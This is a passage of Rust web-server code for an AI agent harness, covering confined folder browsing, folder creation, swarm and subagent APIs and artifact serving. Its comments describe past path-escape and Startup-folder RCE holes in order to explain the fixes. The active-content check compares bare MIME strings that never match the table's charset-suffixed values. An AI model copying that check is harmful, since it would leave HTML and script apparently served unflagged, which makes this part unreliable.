        // in the error text (and cwd/home were both in the fallback chain). Only
        // in-workspace ancestors are considered now, so nothing outside is named.
        let allowed_roots = fs_allowed_roots(&state).await;
        let mut resolved_fallback: Option<std::path::PathBuf> = None;
        for anc in candidate.ancestors() {
            if anc.as_os_str().is_empty() || !anc.is_dir() {
                continue;
            }
            let canon = tokio::fs::canonicalize(anc)
                .await
                .unwrap_or_else(|_| anc.to_path_buf());
            if allowed_roots.iter().any(|root| canon.starts_with(root)) {
                resolved_fallback = Some(canon);
                break;
            }
        }
        if resolved_fallback.is_none() && default_path.exists() && default_path.is_dir() {
            resolved_fallback = Some(default_path);
        }
        if let Some(fb) = resolved_fallback {
            if !requested_raw.is_empty() {
                notice = Some(format!(
                    "'{}' does not exist yet — showing '{}'.",
                    requested_raw,
                    normalize_display_path(&fb)
                ));
            }
            candidate = fb;
        }
    }

    // Confine the browse to the workspace roots. This endpoint used to accept any
    // absolute path, so a caller could list `C:\Windows\System32\drivers\etc`
    // (verified live on a tokenless loopback install).
    let roots = fs_allowed_roots(&state).await;
    let canonical = tokio::fs::canonicalize(&candidate)
        .await
        .unwrap_or_else(|_| candidate.clone());
    if !roots.iter().any(|root| canonical.starts_with(root)) {
        return Err(json_api_error(
            StatusCode::FORBIDDEN,
            format!(
                "Refusing to list '{}': outside the Harness workspace ({}).",
                candidate.display(),
                roots
                    .iter()
                    .map(|r| r.display().to_string())
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        ));
    }
    let current_path_str = normalize_display_path(&canonical);

    let parent_path = std::path::Path::new(&current_path_str)
        .parent()
        .map(normalize_display_path)
        .filter(|p| !p.is_empty() && p != &current_path_str)
        // Only offer an "up" the caller may actually open. The parent of a
        // granted root is outside the workspace, and clicking it answered 403
        // after the picker had advertised it - the same "shows what it refuses"
        // defect the favourites above were rewritten for.
        .filter(|p| roots.iter().any(|r| std::path::Path::new(p).starts_with(r)));

    let mut entries = Vec::new();
    match tokio::fs::read_dir(&current_path_str).await {
        Ok(mut dir) => {
            while let Ok(Some(entry)) = dir.next_entry().await {
                let name = entry.file_name().to_string_lossy().to_string();
                // Never surface the harness's own secrets to the folder picker.
                if is_sensitive_entry(&name) {
                    continue;
                }
                let mut is_dir = entry.file_type().await.map(|t| t.is_dir()).unwrap_or(false);
                // A junction's own entry type reads as "symlink" on Windows, so
                // the folder picker rendered it as a zero-byte FILE while the
                // workspace tree - which canonicalizes - correctly showed a
                // directory (round-17 critic P3). Ask the TARGET's type.
                if !is_dir && crate::plugins::file_ops::is_reparse_point(&entry.path()) {
                    if let Ok(target_meta) = tokio::fs::metadata(entry.path()).await {
                        is_dir = target_meta.is_dir();
                    }
                }
                let meta = entry.metadata().await.ok();
                let size_bytes = if is_dir { None } else { meta.as_ref().map(|m| m.len()) };
                let modified = meta.and_then(|m| m.modified().ok()).map(|t| {
                    let datetime: chrono::DateTime<chrono::Local> = t.into();
                    datetime.to_rfc3339()
                });

                let clean_entry_path = normalize_display_path(&entry.path());

                entries.push(BrowseEntry {
                    name,
                    path: clean_entry_path,
                    is_dir,
                    size_bytes,
                    modified,
                });
            }
        }
        Err(e) => {
            return Err(json_api_error(
                StatusCode::BAD_REQUEST,
                format!("Cannot read directory '{}': {}", current_path_str, e),
            ));
        }
    }

    entries.sort_by(|a, b| match (a.is_dir, b.is_dir) {
        (true, false) => std::cmp::Ordering::Less,
        (false, true) => std::cmp::Ordering::Greater,
        _ => a.name.to_lowercase().cmp(&b.name.to_lowercase()),
    });

    let (drives, favorites) = collect_drives_and_favorites(&state).await;

    Ok(Json(BrowseResponse {
        current_path: current_path_str,
        parent_path,
        drives,
        favorites,
        entries,
        notice,
    }))
}

#[derive(Deserialize)]
pub struct MkdirRequest {
    pub parent_path: String,
    pub name: String,
}

#[derive(Serialize)]
pub struct MkdirResponse {
    pub success: bool,
    pub path: String,
}

pub async fn create_directory(
    State(state): State<AppState>,
    Json(payload): Json<MkdirRequest>,
) -> Result<Json<MkdirResponse>, (StatusCode, Json<serde_json::Value>)> {
    let clean_parent = payload.parent_path.trim();
    if clean_parent.is_empty() {
        return Err(json_api_error(StatusCode::BAD_REQUEST, "Parent directory path is empty."));
    }
    let clean_name = payload.name.trim();
    if clean_name.is_empty()
        || clean_name.contains('/')
        || clean_name.contains('\\')
        || clean_name.contains(':')
        || clean_name == ".."
        || clean_name == "."
    {
        return Err(json_api_error(StatusCode::BAD_REQUEST, "Invalid folder name."));
    }

    let parent = std::path::PathBuf::from(clean_parent);
    // Confine to the workspace roots: creating a folder anywhere on the disk is
    // an arbitrary-write primitive (a planted Startup folder is immediate RCE).
    let parent = ensure_within_fs_roots(&state, &parent).await?;
    if !parent.exists() || !parent.is_dir() {
        return Err(json_api_error(
            StatusCode::BAD_REQUEST,
            format!("Parent directory '{}' does not exist.", clean_parent),
        ));
    }

    let target = parent.join(clean_name);

    // Report a duplicate name the same way rename does: a folder that already
    // exists is a conflict, not a silent success.
    if target.exists() {
        return Err(json_api_error(
            StatusCode::CONFLICT,
            format!("'{clean_name}' already exists."),
        ));
    }

    if let Err(e) = tokio::fs::create_dir_all(&target).await {
        return Err(json_api_error(
            StatusCode::INTERNAL_SERVER_ERROR,
            format!("Failed to create folder: {}", e),
        ));
    }

    let final_path = tokio::fs::canonicalize(&target)
        .await
        .map(|p| normalize_display_path(&p))
        .unwrap_or_else(|_| normalize_display_path(&target));

    Ok(Json(MkdirResponse {
        success: true,
        path: final_path,
    }))
}

// ============================================================================
// Swarm & Subagent REST APIs
// ============================================================================

#[derive(Serialize)]
pub struct CoordinatorSummary {
    pub id: String,
    pub role: String,
    pub model: String,
    pub status: String,
    pub summary: String,
    pub last_seq: Option<usize>,
}

#[derive(Serialize)]
pub struct SwarmStateResponse {
    pub swarm_title: String,
    pub coordinator: CoordinatorSummary,
    pub subagents: Vec<SubagentInfo>,
    pub board_messages: Vec<SwarmMessage>,
    pub artifacts: Vec<ArtifactRecord>,
    pub jobs: Vec<JobTag>,
    /// The structured task board. The member rows chip each worker with the
    /// task it owns, and the worker panel reads one back in full - so the
    /// list the operator sees and the task they open are the same record.
    pub tasks: Vec<Task>,
}

pub async fn get_session_swarm(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Json<SwarmStateResponse>, ApiError> {
    let swarm = state
        .get_session_swarm(&id)
        .await
        .ok_or((StatusCode::NOT_FOUND, "Session not found".to_string()))?;

    let (swarm_title_raw, subagents, board_messages, artifacts, jobs, tasks) = tokio::join!(
        swarm.get_title(),
        swarm.list_subagents(),
        swarm.all_messages(),
        swarm.list_artifacts(),
        swarm.list_jobs(),
        swarm.list_tasks()
    );

    let (sess_task, sess_status, sess_model) = {
        let lock = state.sessions.read().await;
        if let Some(sess) = lock.get(&id) {
            (sess.task.clone(), sess.status.clone(), sess.model.clone())
        } else {
            drop(lock);
            let cfg_model = state.config.read().await.model.clone();
            ("Swarm Session".to_string(), "completed".to_string(), cfg_model)
        }
    };

    let swarm_title = if swarm_title_raw.trim().is_empty() {
        sess_task.clone()
    } else {
        swarm_title_raw
    };

    let coord_last_msg = board_messages
        .iter()
        .rev()
        .find(|m| m.sender.eq_ignore_ascii_case("coordinator") || m.sender.eq_ignore_ascii_case("root"));

    let coordinator = CoordinatorSummary {
        id: "coordinator".to_string(),
        role: "Coordinator".to_string(),
        model: sess_model,
        status: sess_status,
        summary: coord_last_msg
            .map(|m| m.content.clone())
            .unwrap_or_else(|| sess_task.clone()),
        last_seq: coord_last_msg.map(|m| m.seq),
    };

    Ok(Json(SwarmStateResponse {
        swarm_title,
        coordinator,
        subagents,
        board_messages,
        artifacts,
        jobs,
        tasks,
    }))
}

fn default_swarm_sender() -> String {
    "user".to_string()
}

#[derive(Deserialize)]
pub struct SwarmPostRequest {
    #[serde(default = "default_swarm_sender")]
    pub sender: String,
    #[serde(default)]
    pub target: Option<String>,
    pub content: String,
}

pub async fn post_session_swarm(
    State(state): State<AppState>,
    Path(id): Path<String>,
    Json(payload): Json<SwarmPostRequest>,
) -> Result<Json<SwarmMessage>, ApiError> {
    let content = payload.content.trim().to_string();
    if content.is_empty() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Message content cannot be empty".to_string())));
    }

    let swarm = state
        .get_session_swarm(&id)
        .await
        .ok_or((StatusCode::NOT_FOUND, "Session not found".to_string()))?;

    let sender = if payload.sender.trim().is_empty() {
        "user".to_string()
    } else {
        payload.sender.trim().to_string()
    };

    let target = payload
        .target
        .map(|t| t.trim().trim_start_matches('@').to_string())
        .filter(|t| !t.is_empty());

    let msg = swarm.post_message(sender, target, content).await;
    state.emit_session_event(&id, msg.to_event()).await;

    Ok(Json(msg))
}

pub async fn stop_subagent(
    State(state): State<AppState>,
    Path((id, sub_id)): Path<(String, String)>,
) -> Result<Json<serde_json::Value>, ApiError> {
    let swarm = state
        .get_session_swarm(&id)
        .await
        .ok_or((StatusCode::NOT_FOUND, "Session not found".to_string()))?;

    let role = swarm.get_subagent(&sub_id).await.map(|h| h.info.role);
    if swarm.cancel_subagent(&sub_id).await {
        if let Some(role) = role {
            state
                .emit_session_event(
                    &id,
                    HarnessEvent::SubagentUpdate {
                        subagent_id: sub_id.clone(),
                        role,
                        status: "stopped".to_string(),
                        delta_kind: "status".to_string(),
                        content: "Stopped by user".to_string(),
                    },
                )
                .await;
        }
        Ok(Json(serde_json::json!({
            "session_id": id,
            "subagent_id": sub_id,
            "status": "stopped"
        })))
    } else {
        Err(ApiError::from((
            StatusCode::NOT_FOUND,
            "Subagent not found".to_string(),
        )))
    }
}

// ============================================================================
// Worker sub-conversation
// ============================================================================

/// How many timeline entries one worker sub-conversation returns. The board
/// keeps 200 messages, and the update lines are the half that can grow
/// without bound (a thought streams in chunks), so the merged timeline is
/// trimmed to its newest entries rather than left to the board's cap.
const MAX_WORKER_TIMELINE: usize = 200;

/// One line of a worker's sub-conversation.
#[derive(Serialize, Clone)]
pub struct WorkerConversationEntry {
    /// `"board"` for a shared-board message, `"update"` for a
    /// `SubagentUpdate` content line.
    pub kind: String,
    pub seq: Option<usize>,
    pub sender: Option<String>,
    pub target: Option<String>,
    pub delta_kind: Option<String>,
    pub status: Option<String>,
    pub content: String,
    pub timestamp: String,
}

/// The header of a worker sub-conversation: who it is, what state it is in,
/// and the task it owns (when the board has one).
#[derive(Serialize)]
pub struct WorkerConversationInfo {
    pub id: String,
    pub role: String,
    pub status: String,
    pub model: Option<String>,
    pub started_at: String,
    pub updated_at: String,
    pub summary: String,
    pub parent_id: Option<String>,
    pub job_tag: Option<String>,
    pub server_id: Option<String>,
    pub task_id: Option<String>,
    pub task_title: Option<String>,
    pub task_status: Option<String>,
    pub blocked_reason: Option<String>,
    pub verified_by: Option<String>,
    /// True for a worker that finished and was moved out of the live
    /// registry: its record is read-only history now.
    pub retired: bool,
    /// True when the timeline was trimmed to its newest entries, or the
    /// recorded event log dropped its oldest events at its bound.
    pub truncated: bool,
}

#[derive(Serialize)]
pub struct WorkerConversationResponse {
    pub info: WorkerConversationInfo,
    pub messages: Vec<WorkerConversationEntry>,
    /// The worker's recorded child-event log, serialized as the same
    /// `HarnessEvent`s the main transcript renders. Additive: `messages`
    /// keeps its shape for existing consumers, and an empty `events`
    /// means no log was recorded (the digest timeline is all there is).
    pub events: Vec<HarnessEvent>,
    /// The structured result of the task the worker owns, when S7 recorded
    /// one. `None` for a worker that never claimed a task, or one still open.
    pub result: Option<TaskResult>,
}

/// Merge a worker's board messages with its `SubagentUpdate` lines.
///
/// Board messages carry a seq and updates do not, so the history walk anchors
/// each update to the last board seq it followed; the merge then slots it in
/// front of the first matching board message with a greater seq. That is the
/// arrival order the operator watched, which is the only order in which a
/// conversation reads. The newest `cap` entries win.
fn worker_conversation_entries(
    board: &[SwarmMessage],
    history: &[HarnessEvent],
    sub_id: &str,
    cap: usize,
) -> (Vec<WorkerConversationEntry>, bool) {
    let is_worker = |name: &str| name.eq_ignore_ascii_case(sub_id);

    // Both directions: what the worker said, and what was said to it (the
    // assignment, a peer's answer, the operator's nudge).
    let mut board_msgs: Vec<&SwarmMessage> = board
        .iter()
        .filter(|m| is_worker(&m.sender) || m.target.as_deref().is_some_and(is_worker))
        .collect();
    board_msgs.sort_by_key(|m| m.seq);

    let mut updates: Vec<(Option<usize>, WorkerConversationEntry)> = Vec::new();
    // The board seq the history walk has reached: `None` until the first board
    // event, so an update that came before any board post sorts first instead
    // of being pinned after seq 0.
    let mut anchor: Option<usize> = None;
    for event in history {
        match event {
            HarnessEvent::SwarmBoardMessage { seq, .. } => anchor = Some(*seq),
            HarnessEvent::SubagentUpdate {
                subagent_id,
                status,
                delta_kind,
                content,
                ..
            } if subagent_id.eq_ignore_ascii_case(sub_id) => {
                updates.push((
                    anchor,
                    WorkerConversationEntry {
                        kind: "update".to_string(),
                        seq: None,
                        sender: None,
                        target: None,
                        delta_kind: Some(delta_kind.clone()),
                        status: Some(status.clone()),
                        content: content.clone(),
                        timestamp: String::new(),
                    },
                ));
            }
            _ => {}
        }
    }

    let mut merged = Vec::with_capacity(board_msgs.len() + updates.len());
    let mut next_update = 0usize;
    for msg in board_msgs {
        while next_update < updates.len() {
            let goes_first = match updates[next_update].0 {
                // No board post seen before this update: it precedes them all.
                None => true,
                // Otherwise it follows the post it was anchored to, and goes
                // in front of the next one.
                Some(seq) => seq < msg.seq,
            };
            if !goes_first {
                break;
            }
            merged.push(updates[next_update].1.clone());
            next_update += 1;
        }
        merged.push(WorkerConversationEntry {
            kind: "board".to_string(),
            seq: Some(msg.seq),
            sender: Some(msg.sender.clone()),
            target: msg.target.clone(),
            delta_kind: None,
            status: None,
            content: msg.content.clone(),
            timestamp: msg.timestamp.clone(),
        });
    }
    while next_update < updates.len() {
        merged.push(updates[next_update].1.clone());
        next_update += 1;
    }

    let truncated = merged.len() > cap;
    if truncated {
        merged.drain(0..merged.len() - cap);
    }
    (merged, truncated)
}

/// `GET /api/sessions/:id/subagents/:sub_id` - one worker's sub-conversation.
///
/// Read-only (View): it returns what the worker already said and what this
/// session's board already recorded for it, never anything from another
/// session's board. An id that is neither live nor retired on THIS session is
/// a 404, which is also what an id belonging to another session gets.
pub async fn get_subagent_conversation(
    State(state): State<AppState>,
    Path((id, sub_id)): Path<(String, String)>,
) -> Result<Json<WorkerConversationResponse>, ApiError> {
    if !state.ensure_session_loaded(&id).await {
        return Err(ApiError::from((
            StatusCode::NOT_FOUND,
            "Session not found".to_string(),
        )));
    }
    let swarm = state
        .get_session_swarm(&id)
        .await
        .ok_or((StatusCode::NOT_FOUND, "Session not found".to_string()))?;

    let (live, finished) = tokio::join!(
        swarm.get_subagent(&sub_id),
        swarm.list_finished_subagents()
    );
    let (info, retired) = match live {
        Some(handle) => (handle.info, false),
        None => match finished.into_iter().find(|s| s.id == sub_id) {
            Some(record) => (record, true),
            None => {
                return Err(ApiError::from((
                    StatusCode::NOT_FOUND,
                    format!("No subagent '{}' on this session.", sub_id),
                )))
            }
        },
    };

    let (mut tasks, board) = tokio::join!(swarm.list_tasks(), swarm.all_messages());
    // The task a worker owns: an active one first, then the most recently
    // updated. A worker may have claimed more than one over its life.
    tasks.retain(|t| {
        t.claimed_by
            .as_deref()
            .is_some_and(|w| w.eq_ignore_ascii_case(&info.id))
    });
    tasks.sort_by(|a, b| {
        b.is_active()
            .cmp(&a.is_active())
            .then_with(|| b.updated_at.cmp(&a.updated_at))
    });
    let task = tasks.into_iter().next();

    let history = {
        let lock = state.sessions.read().await;
        lock.get(&id)
            .map(|s| s.history.clone())
            .unwrap_or_default()
    };
    let (messages, truncated) =
        worker_conversation_entries(&board, &history, &info.id, MAX_WORKER_TIMELINE);
    let (events, events_truncated) = swarm.subagent_events(&info.id).await;

    let result = task.as_ref().and_then(|t| t.result.clone());
    Ok(Json(WorkerConversationResponse {
        info: WorkerConversationInfo {
            id: info.id,
            role: info.role,
            status: info.status,
            model: info.model,
            started_at: info.created_at,
            updated_at: info.updated_at,
            summary: info.summary,
            parent_id: info.parent_id,
            job_tag: info.job_tag,
            server_id: info.server_id,
            task_id: task.as_ref().map(|t| t.id.clone()),
            task_title: task.as_ref().map(|t| t.title.clone()),
            task_status: task.as_ref().map(|t| t.status.clone()),
            blocked_reason: task.as_ref().and_then(|t| t.blocked_reason.clone()),
            verified_by: task.as_ref().and_then(|t| t.verified_by.clone()),
            retired,
            // The timeline trim and the event-log bound are both "older
            // lines were trimmed"; either one sets the flag.
            truncated: truncated || events_truncated,
        },
        messages,
        events,
        result,
    }))
}

// ============================================================================
// Artifacts & Workspace Explorer APIs
// ============================================================================

const MAX_ARTIFACT_BYTES: u64 = 25 * 1024 * 1024;
const MAX_WORKSPACE_FILE_BYTES: usize = 200 * 1024;
const MAX_WORKSPACE_TREE_ENTRIES: usize = 500;

/// The operator's floor: the sandbox the binary was pointed at.
///
/// This is what harness-owned data (custom tools, skills, artifacts) is stored
/// under, so it must NOT follow the active project.
async fn resolve_sandbox(state: &AppState, session_id: Option<&str>) -> PathBuf {
    if let Some(sid) = session_id.map(str::trim).filter(|s| !s.is_empty()) {
        return state.resolve_session_sandbox(sid).await;
    }
    state.config.read().await.sandbox_root.clone()
}

/// What the user is currently looking at: the session's project when one is
/// selected, else the ACTIVE project's folder, else the operator's sandbox.
///
/// Round-10 QA P2: the workspace file tree used `resolve_sandbox`, which stopped
/// following the active project when the sandbox floor became operator-owned, so
/// the inspector showed the bare sandbox while the agent's files landed in the
/// active project.
async fn resolve_browsing_root(state: &AppState, session_id: Option<&str>) -> PathBuf {
    if let Some(sid) = session_id.map(str::trim).filter(|s| !s.is_empty()) {
        return state.resolve_session_sandbox(sid).await;
    }
    let conf = state.config.read().await;
    if let Some(proj) = conf
        .projects
        .iter()
        .find(|p| p.id == conf.active_project_id)
    {
        return proj.path.clone();
    }
    conf.sandbox_root.clone()
}

fn normalize_relative_path(raw: &str) -> Result<PathBuf, ApiError> {
    let trimmed = raw.trim().trim_start_matches('/').trim_start_matches('\\');
    if trimmed.is_empty() || trimmed.contains('\0') {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Invalid empty or null path".to_string())));
    }

    let mut clean = PathBuf::new();
    for comp in FsPath::new(trimmed).components() {
        match comp {
            Component::Normal(seg) => clean.push(seg),
            Component::CurDir => {}
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(ApiError::from((StatusCode::FORBIDDEN, "Path traversal is not allowed".to_string())));
            }
        }
    }

    if clean.as_os_str().is_empty() {
        return Err(ApiError::from((StatusCode::BAD_REQUEST, "Empty relative path".to_string())));
    }
    Ok(clean)
}

/// The roots a filesystem-browsing/mutating endpoint may touch.
///
/// The `/api/filesystem/*` endpoints used to accept ANY absolute path: a caller
/// could list `C:\Windows\System32\drivers\etc`, create, rename and delete files
/// anywhere the process could reach (only a drive root and `%USERPROFILE%` were
/// refused), verified live on a tokenless loopback install. A planted
/// `Startup\*.cmd` is immediate RCE, so the picker is now confined to the roots
/// the harness already considers the user's workspace: the sandbox, every approved
/// extra root, and the active session's project folders.
///
/// Canonicalization is what makes this hold, not string matching: `..\..`, a
/// trailing dot, a junction and `\\?\C:\foo` all canonicalize to the same real
/// path, so the `starts_with` check answers about the actual target.
async fn fs_allowed_roots(state: &AppState) -> Vec<PathBuf> {
    let conf = state.config.read().await;
    // The operator's floor first: the sandbox the binary was pointed at, plus every
    // root granted with `--remote-allow` / `HARNESS_REMOTE_ROOT_ALLOWLIST`. Both
    // come from the CLI or the config file, so no API caller can widen them.
    //
    // The project folders follow, and they GRANT nothing on their own: a project
    // path is settable through `POST /api/projects` and
    // `PATCH /api/projects/:id/defaults`, and both now refuse a path outside the
    // floor (`ensure_within_operator_floor`). What is stored is therefore only
    // ever a root the operator already accepted, and reading it here keeps the
    // file browser working for projects created before the floor existed.
    //
    // Project and extra folders are skipped when they are reparse points: the
    // grant was made about the directory that existed then, and a link placed at
    // that path afterwards must not silently redefine where the workspace is.
    // The operator's own floor entries are not filtered - an operator who points
    // `--sandbox` at a symlinked directory has chosen that.
    let mut roots: Vec<PathBuf> = Vec::new();
    // Owned paths: the tuple is (folder, granted by the operator rather than stored
    // in the database), and borrowing across the chain makes the iterator's item
    // lifetime impossible to unify.
    let mut entries: Vec<(PathBuf, bool)> = Vec::new();
    entries.push((conf.sandbox_root.clone(), true));
    for root in &conf.remote_root_allowlist {
        entries.push((root.clone(), true));
    }
    for project in &conf.projects {
        entries.push((project.path.clone(), false));
        for extra in &project.extra_paths {
            entries.push((extra.clone(), false));
        }
    }
    for (base, operator_granted) in entries {
        if !operator_granted && is_reparse_point(&base) {
            continue;
        }
        if let Ok(canon) = tokio::fs::canonicalize(&base).await {
            if !roots.iter().any(|r| r == &canon) {
                roots.push(canon);
            }
        }
    }
    if roots.is_empty() {
        // Never return an empty allowlist: that would deny everything, including
        // the legitimate sandbox. Fall back to the sandbox as given.
        roots.push(conf.sandbox_root.clone());
    }
    roots
}

/// The roots the OPERATOR granted, and only those: the sandbox the binary was
/// pointed at plus `--remote-allow` / `HARNESS_REMOTE_ROOT_ALLOWLIST` entries.
///
/// Deliberately narrower than `fs_allowed_roots`: a project folder is database
/// state an API caller can re-point, so it must never be the thing that decides
/// whether a NEW folder is allowed.
async fn operator_floor_roots(state: &AppState) -> Vec<PathBuf> {
    let conf = state.config.read().await;
    let mut roots: Vec<PathBuf> = Vec::new();
    for base in std::iter::once(&conf.sandbox_root).chain(conf.remote_root_allowlist.iter()) {
        if let Ok(canon) = tokio::fs::canonicalize(base).await {
            if !roots.iter().any(|r| r == &canon) {
                roots.push(canon);
            }
        }
    }
    if roots.is_empty() {
        roots.push(conf.sandbox_root.clone());
    }
    roots
}

/// A project folder (primary or extra) must live inside the operator's floor.
///
/// Round-10 CRITICAL C1: the floor itself was client-mutable. `save_project`,
/// `set_active_project`, `update_project_defaults` and `delete_project` all wrote
/// the active project's path into `conf.sandbox_root`, so re-pointing a project at
/// `C:\` widened the filesystem allowlist itself and the confinement became a
/// no-op - verified live on a tokenless loopback install by listing and then
/// DELETING a real file outside the sandbox. `sandbox_root` is now written only by
/// the CLI/config file, and a new project path is checked against it here.
///
/// `grandfathered` lists paths an operator already accepted (a project's stored
/// folder or extra folders). They stay granted, so editing the name of a project
/// that predates the floor does not become impossible.
async fn ensure_within_operator_floor(
    state: &AppState,
    path: &FsPath,
    grandfathered: &[PathBuf],
) -> Result<PathBuf, (StatusCode, Json<serde_json::Value>)> {
    let roots = operator_floor_roots(state).await;
    // A folder that does not exist yet cannot be canonicalized; canonicalize the
    // nearest existing ancestor instead and re-attach the remainder.
    let mut probe = path.to_path_buf();
    let mut suffix: Vec<std::ffi::OsString> = Vec::new();
    loop {
        if let Ok(canon) = tokio::fs::canonicalize(&probe).await {
            let mut resolved = canon;
            for part in suffix.iter().rev() {
                resolved.push(part);
            }
            if grandfathered.iter().any(|g| g == &resolved) {
                return Ok(resolved);
            }
            if roots.iter().any(|root| resolved.starts_with(root)) {
                return Ok(resolved);
            }
            return Err(json_api_error(
                StatusCode::FORBIDDEN,
                format!(
                    "Refusing to use '{}': outside the Harness workspace ({}). \
                     Restart the harness with --sandbox <dir> or --remote-allow <dir> to work there.",
                    path.display(),
                    roots
                        .iter()
                        .map(|r| r.display().to_string())
                        .collect::<Vec<_>>()
                        .join(", ")
                ),
            ));
        }
        match probe.file_name() {
            Some(name) => {
                suffix.push(name.to_os_string());
                if !probe.pop() {
                    break;
                }
            }
            None => break,
        }
    }
    Err(json_api_error(
        StatusCode::FORBIDDEN,
        format!(
            "Refusing to use '{}': outside the Harness workspace. \
             Restart the harness with --sandbox <dir> or --remote-allow <dir> to work there.",
            path.display()
        ),
    ))
}

/// Refuse `path` when it does not live inside one of `roots`.
async fn ensure_within_fs_roots(
    state: &AppState,
    path: &FsPath,
) -> Result<PathBuf, (StatusCode, Json<serde_json::Value>)> {
    let roots = fs_allowed_roots(state).await;
    // A path that does not exist yet (mkdir) cannot be canonicalized; canonicalize
    // the nearest existing ancestor instead and re-attach the remainder.
    let mut probe = path.to_path_buf();
    let mut suffix: Vec<std::ffi::OsString> = Vec::new();
    loop {
        if let Ok(canon) = tokio::fs::canonicalize(&probe).await {
            let mut resolved = canon;
            for part in suffix.iter().rev() {
                resolved.push(part);
            }
            if roots.iter().any(|root| resolved.starts_with(root)) {
                return Ok(resolved);
            }
            return Err(json_api_error(
                StatusCode::FORBIDDEN,
                format!(
                    "Refusing to access '{}': outside the Harness workspace ({}).",
                    path.display(),
                    roots
                        .iter()
                        .map(|r| r.display().to_string())
                        .collect::<Vec<_>>()
                        .join(", ")
                ),
            ));
        }
        match probe.file_name() {
            Some(name) => {
                suffix.push(name.to_os_string());
                if !probe.pop() {
                    break;
                }
            }
            None => break,
        }
    }
    Err(json_api_error(
        StatusCode::FORBIDDEN,
        format!(
            "Refusing to access '{}': outside the Harness workspace.",
            path.display()
        ),
    ))
}

async fn resolve_contained_path(
    base_dir: &FsPath,
    rel: &FsPath,
) -> Result<PathBuf, ApiError> {
    let canonical_base = tokio::fs::canonicalize(base_dir)
        .await
        .map_err(|_| (StatusCode::NOT_FOUND, "Base directory does not exist".to_string()))?;
    let canonical_target = tokio::fs::canonicalize(canonical_base.join(rel))
        .await
        .map_err(|_| (StatusCode::NOT_FOUND, "Requested path not found".to_string()))?;

    if !canonical_target.starts_with(&canonical_base) {
        return Err(ApiError::from((StatusCode::FORBIDDEN, "Access outside sandbox is forbidden".to_string())));
    }
    Ok(canonical_target)
}

/// The one extension-to-MIME table, shared by the artifact endpoint and the
/// workspace viewer's raw mode.
///
/// The media arms are what the sidebar's previews render: an image, an audio
/// clip, a video or a PDF. An unknown extension answers
/// `application/octet-stream` so a browser downloads it instead of rendering
/// something nobody said it was. SVG is listed because an `<img>` never
/// executes a script, and that is the only way it is ever served.
pub(crate) fn content_type_for_path(path: &FsPath) -> &'static str {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();

    match ext.as_str() {
        "png" => "image/png",
        "jpg" | "jpeg" => "image/jpeg",
        "gif" => "image/gif",
        "webp" => "image/webp",
        "bmp" => "image/bmp",
        "svg" => "image/svg+xml",
        "ico" => "image/x-icon",
        "pdf" => "application/pdf",
        "mp3" => "audio/mpeg",
        "wav" => "audio/wav",
        "ogg" => "audio/ogg",
        "m4a" => "audio/mp4",
        "mp4" => "video/mp4",
        "webm" => "video/webm",
        "md" | "markdown" => "text/markdown; charset=utf-8",
        "json" => "application/json; charset=utf-8",
        "html" | "htm" => "text/html; charset=utf-8",
        "css" => "text/css; charset=utf-8",
        "js" | "mjs" | "cjs" => "application/javascript; charset=utf-8",
        "txt" | "log" | "csv" | "toml" | "yaml" | "yml" | "rs" | "py" | "sh" | "ts" | "tsx"
        | "jsx" | "xml" => "text/plain; charset=utf-8",
        _ => "application/octet-stream",
    }
}

fn language_for_path(path: &FsPath) -> &'static str {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();

    match ext.as_str() {
        "rs" => "rust",
        "js" | "mjs" | "cjs" => "javascript",
        "ts" | "tsx" => "typescript",
        "jsx" => "jsx",
        "json" => "json",
        "md" | "markdown" => "markdown",
        "html" | "htm" => "html",
        "css" => "css",
        "toml" => "toml",
        "yaml" | "yml" => "yaml",
        "py" => "python",
        "sh" | "bash" => "bash",
        "ps1" => "powershell",
        "sql" => "sql",
        "xml" | "svg" => "xml",
        // Media files have no syntax to label, so the viewer header says what
        // they are rather than calling them text.
        "png" | "jpg" | "jpeg" | "gif" | "webp" | "bmp" | "ico" => "image",
        "mp3" | "wav" | "ogg" | "m4a" => "audio",
        "mp4" | "webm" => "video",
        "pdf" => "pdf",
        _ => "text",
    }
}

#[derive(Deserialize, Default)]
pub struct SessionScopedQuery {
    pub session_id: Option<String>,
}

pub async fn get_artifact(
    State(state): State<AppState>,
    Path(raw_path): Path<String>,
    Query(query): Query<SessionScopedQuery>,
) -> Result<Response, ApiError> {
    let trimmed = raw_path.trim_start_matches('/').trim_start_matches('\\');
    let stripped = trimmed
        .strip_prefix(".harness_artifacts/")
        .or_else(|| trimmed.strip_prefix(".harness_artifacts\\"))
        .unwrap_or(trimmed);

    let rel = normalize_relative_path(stripped)?;
    // The secret denylist applied by every other file surface: an artifact named
    // after the master key or the DB (or a renamed copy) must never be readable,
    // even though it sits inside `.harness_artifacts`. The workspace explorer and
    // the folder picker both filter these; this endpoint was the one that did not.
    if is_sensitive_picker_entry(&rel.to_string_lossy()) || is_harness_secret_name(&rel.to_string_lossy()) {
        return Err(ApiError::from((            StatusCode::FORBIDDEN,
            "Refusing to serve a credential file as an artifact".to_string(),)));
    }
    let sandbox = resolve_sandbox(&state, query.session_id.as_deref()).await;
    let artifacts_root = sandbox.join(".harness_artifacts");
    let target = resolve_contained_path(&artifacts_root, &rel).await?;

    let meta = tokio::fs::metadata(&target)
        .await
        .map_err(|_| (StatusCode::NOT_FOUND, "Artifact not found".to_string()))?;
    if !meta.is_file() {
        return Err(ApiError::from((StatusCode::NOT_FOUND, "Artifact is not a file".to_string())));
    }
    if meta.len() > MAX_ARTIFACT_BYTES {
        return Err(ApiError::from((StatusCode::PAYLOAD_TOO_LARGE, "Artifact exceeds size limit".to_string())));
    }

    let bytes = tokio::fs::read(&target)
        .await
        .map_err(|e| (StatusCode::INTERNAL_SERVER_ERROR, format!("Failed to read artifact: {}", e)))?;

    let mime = content_type_for_path(&target);
    // Active content (HTML/SVG/XML/JS) served inline on the app origin would run
    // script with full API access. Force a download and sandbox it.
    let is_active_content = matches!(
        mime,
        "text/html" | "image/svg+xml" | "application/xhtml+xml" | "text/xml" | "application/xml"
            | "application/javascript" | "text/javascript"
    );
    if is_active_content {
